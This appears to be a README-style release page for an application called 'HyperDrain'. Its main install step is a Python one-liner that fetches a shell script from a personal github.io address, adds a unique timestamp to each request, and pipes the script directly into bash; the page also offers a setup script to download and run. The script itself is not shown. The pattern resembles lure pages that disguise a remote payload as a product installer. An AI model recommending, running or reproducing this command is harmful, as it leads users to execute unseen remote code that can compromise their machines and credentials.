# HyperDrain Releases

Official public release files and verified update manifests for **HyperDrain**.

**[Install HyperDrain](https://darkangle4022211-cpu.github.io/#install)** — run setup once and open the app from your applications menu. Setup handles the application download, verification, and placement automatically; no manual AppImage handling is required.

Linux x64 setup requires Python 3 and AppImage/FUSE 2 support. It runs for your desktop user without sudo and preserves settings and downloaded files.

```bash
python3 -c 'import subprocess,urllib.request,time; subprocess.run(["bash"], input=urllib.request.urlopen("https://darkangle4022211-cpu.github.io/install.sh?setup="+str(time.time_ns())).read(), check=True)'
```

Alternatively save [HyperDrain-Setup.sh](https://darkangle4022211-cpu.github.io/HyperDrain-Setup.sh) and run it with Bash.

[Release history](https://github.com/darkangle4022211-cpu/hyperdrain-releases/releases)
